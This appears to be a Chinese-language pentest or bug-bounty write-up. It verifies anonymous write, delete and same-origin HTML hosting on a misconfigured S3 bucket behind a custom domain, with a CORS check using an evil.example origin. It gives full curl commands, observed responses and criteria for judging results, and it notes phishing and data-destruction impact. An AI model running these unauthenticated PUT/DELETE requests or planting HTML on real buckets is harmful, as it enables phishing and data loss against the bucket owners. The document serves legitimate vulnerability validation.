# S3 自定义域桶匿名写面验证：匿名 PutObject / DeleteObject + 同源 HTML 渲染 + CORS 全放开

## 一、结论

某自有对象存储桶（自定义域名 CNAME 到 AWS S3，Cloudflare 前置，区域 ap-south-1）在**未开启 S3 Block Public Access** 的情况下，桶策略对匿名调用者同时放开了读与写两套动作：

| 能力 | 请求 | 命中结果 |
|---|---|---|
| 桶级列举 | `GET /?list-type=2&max-keys=3` | `200` + `<ListBucketResult>`，可翻页枚举 |
| 对象读取 | `GET /<Key>` | `200`，正文即对象字节 |
| **对象写入** | `PUT /<Key>`（无任何凭据） | **`200`**，对象真实落地 |
| **对象删除** | `DELETE /<Key>`（无任何凭据） | **`204`**，再读 404 |
| **内容类型自定** | `PUT` 自带 `Content-Type: text/html` | 回读即 `text/html`，在桶自有域名下**同源渲染** |
| CORS | `OPTIONS` + `Origin: https://evil.example` | `200` + `access-control-allow-origin: *` + `allow-methods: GET, POST, PUT` |

即：任意匿名人可在目标组织自有域名下写入、覆盖、删除任意对象，并让其中的 HTML 在同源下渲染。写入与删除是同一桶上两个独立的配置缺失，只验读面会漏掉。

## 二、前置条件

1. 目标桶以**自定义域名**对外（CNAME → S3），响应头可见 `x-amz-request-id` / `etag` / `x-amz-bucket-region`，CDN 侧常见 `server: cloudflare`。也可换用 `<bucket>.s3.<region>.amazonaws.com` 原生域名，但自定义域才具备"同源渲染"的品牌域价值。
2. 已确认匿名 `ListBucket` 或至少 `GetObject` 返回 200（读面基线）。写面是独立配置，读面 403 时也值得单独打一发 PUT 排除。
3. **必须直连**：本机存在 mitm 代理时，`curl --noproxy '*'`（或 requests `trust_env=False`）是硬要求；否则 200 会被改写成 403/502/000，这是本类目标最常见的假阴性来源。
4. 写入验证**必须使用可回滚的专用测试 key**，验证后立即 DELETE 并回读 404，避免污染业务桶。
5. 禁止对桶内既有业务对象做覆盖/删除；只碰自己新建的 key。

## 三、复现步骤（全部实测）

```bash
B=https://<bucket-host>          # 换为目标桶自定义域名
K="iNNN-write-proof-$(date +%s).txt"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

### 步骤 0：匿名列举（读面基线）

```bash
curl -sS -i --noproxy '*' -m 30 -A "$UA" "$B/?list-type=2&max-keys=3"
```

命中：`HTTP/2 200` + `content-type: application/xml` + `x-amz-bucket-region: ap-south-1`，正文含 `<ListBucketResult ...><Name>...</Name><KeyCount>3</KeyCount><IsTruncated>true</IsTruncated>`。

判读要点：必须看到 `<ListBucketResult>` XML；若返回的是 SPA 首页 HTML 或 `AccessDenied`，说明是站点回落/桶私有，不能据此判泄露。

### 步骤 1：匿名 PUT（写面主判据）

```bash
curl -sS -i --noproxy '*' -m 30 -A "$UA" -X PUT \
  -H 'Content-Type: text/plain' \
  --data-binary 'anon-write-verification-189' "$B/$K"
```

实测响应：

```
HTTP/2 200
content-length: 0
x-amz-request-id: 09958QNHC1PXW2EM
x-amz-server-side-encryption: AES256
server: cloudflare
etag: "9a148f1a9f254ffa50c3cc06a16629de"
```

判据：`200`（或部分实现 `204`）+ `etag` + `x-amz-request-id`。`403 AccessDenied` ⇒ 写面关闭，收手。

### 步骤 2：回读验证（排除假 200）

```bash
curl -sS --noproxy '*' -m 30 -A "$UA" -w '\n[%{http_code} %{size_download}]\n' "$B/$K"
```

判据：`200`，`size_download` 等于提交字节数，正文与提交内容**逐字节一致**。只有 PUT 200 而无回读一致，不能判写面成立（可能是反代伪造 200/缓存）。

### 步骤 3：匿名 DELETE（可销毁性）

```bash
curl -sS -o /dev/null -X DELETE --noproxy '*' -m 30 "$B/$K" -w 'DELETE=%{http_code}\n'   # 期望 204
curl -sS -o /dev/null --noproxy '*' -m 30 "$B/$K" -w 'GET-after=%{http_code}\n'          # 期望 404
```

判据：`204` + 回读 `404`。`204` 是 S3 DeleteObject 的标准成功码；`200` 也可能出现，关键看回读。

### 步骤 4：Content-Type 自定 → 自有域名同源 HTML 渲染

```bash
K2="iNNN-render-$(date +%s).html"
curl -sS -o /dev/null -X PUT --noproxy '*' -m 30 -A "$UA" \
  -H 'Content-Type: text/html; charset=utf-8' \
  --data-binary '<!doctype html><html><head><title>write proof</title></head><body><h1>anonymous write</h1></body></html>' \
  "$B/$K2" -w 'PUT=%{http_code}\n'
curl -sS -D - --noproxy '*' -m 30 -A "$UA" "$B/$K2" -o /dev/null | grep -iE 'HTTP/|content-type|x-content-type'
```

判据：`200` + `content-type: text/html; charset=utf-8`，正文为提交的 HTML。若响应带 `Content-Disposition: attachment` 或 `X-Content-Type-Options: nosniff`，浏览器不会内联渲染，降级为纯文件托管。Cloudflare 可能追加 challenge-platform 脚本，但不改内容类型即不影响结论。

### 步骤 5：CORS 全放开（任意站点可跨域写入）

```bash
curl -sS -i -X OPTIONS --noproxy '*' -m 30 \
  "$B/$K2" -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: PUT' \
  -H 'Access-Control-Request-Headers: content-type'
```

实测响应：

```
HTTP/2 200
access-control-allow-origin: *
access-control-allow-methods: GET, POST, PUT
access-control-allow-headers: content-type
access-control-max-age: 3000
```

判据：`access-control-allow-origin: *` 且 allow-methods 含 `PUT`。这意味着任意站点可在受害者浏览器内跨域写入/覆盖该桶对象。

### 步骤 6：清理与阴性对照

```bash
curl -sS -o /dev/null -X DELETE --noproxy '*' "$B/$K2" -w 'cleanup=%{http_code}\n'
curl -sS -o /dev/null --noproxy '*' "$B/$K2" -w 'GET-after-cleanup=%{http_code}\n'   # 期望 404
```

阴性对照（证明 200 是该桶自身配置缺失，而非厂商/CDN 通配）：

- 同组织同命名格式的 prod 桶 → Cloudflare `error 1014`（域名不可达/CNAME 未配置），不能据此判通配。
- 同组织其他私有桶匿名 ListBucket → `403 AccessDenied`，说明组内并非全开放。

## 四、判据汇总

| 观察 | 判定 |
|---|---|
| PUT 200 + GET 200 且字节一致 | 匿名写成立 |
| DELETE 204 + GET 404 | 匿名删成立（可销毁性） |
| PUT 200 但 GET 403/404 | 写面存疑（可能只写不可读），不能判完整写面 |
| GET `text/html` 且无 nosniff/attachment | 自有域同源内容托管面成立 |
| ACAO `*` + allow-methods 含 PUT | 任意站点跨域写入面成立 |
| PUT 403 AccessDenied | 桶策略已禁匿名写，收手 |
| PUT 200 但回读内容不符 | 代理/缓存伪造，重试直连并核对 content-length/etag |

## 五、失败时的常见原因

1. **本机代理改写**：未加 `--noproxy '*'`，200 被代理改成 403/502/000 —— 先用同域已知可读对象做阳性对照。
2. **写面已修**：桶策略只放开了 List/Get，PUT 返回 `403 AccessDenied`（错误体常含 `AccessDenied` 或 `not authorized`）。
3. **只读缓存/SPA 回落**：GET 任意 key 都 200 但返回同一 HTML 首页 —— 必须核对 `content-type`、`content-length` 与正文是否等于提交内容。
4. **CDN 缓存**：PUT 后立即 GET 可能命中旧缓存，加随机 query 或 `Cache-Control: no-cache` 重读。
5. **对象锁 / 版本控制**：开启 Object Lock 的桶 PUT 会报 `InvalidRequest`；开启 Versioning 的桶 DELETE 只加删除标记，不代表对象物理删除。
6. **自定义域未绑定桶**：Cloudflare error 1014/1016 说明域名未解析到桶，换原生 S3 域名或从页面/JS 里找正确桶域名。

## 六、影响与边界

- **品牌域任意内容托管**：攻击者可投放 `text/html` 钓鱼页（OTP/钱包助记词/兑换凭证窃取），链接挂在目标官方域名下，可绕过基于域名白名单的安全策略；CORS `*` 进一步允许任意第三方页面在受害者浏览器内写入。
- **数据完整性与可销毁性**：匿名 DELETE 意味着桶内全部对象可被任意第三方删除；匿名 PUT 可覆盖既有对象（验证时严禁覆盖业务对象）。
- **供应链风险（需另行坐实）**：若桶内存在被 Lambda/S3 事件消费的导入前缀（如 CSV 上传目录），匿名写入等于向平台的数据导入链路注入任意数据。此消费链路**未实测坐实**，只能作为风险外推，不能写成 RCE/发卡已打通。
- **不作为独立漏洞重复计数**：本条是读面暴露（匿名 ListBucket/GetObject）的写面升级；若同一桶已有读面条目，应引用而非重复入库。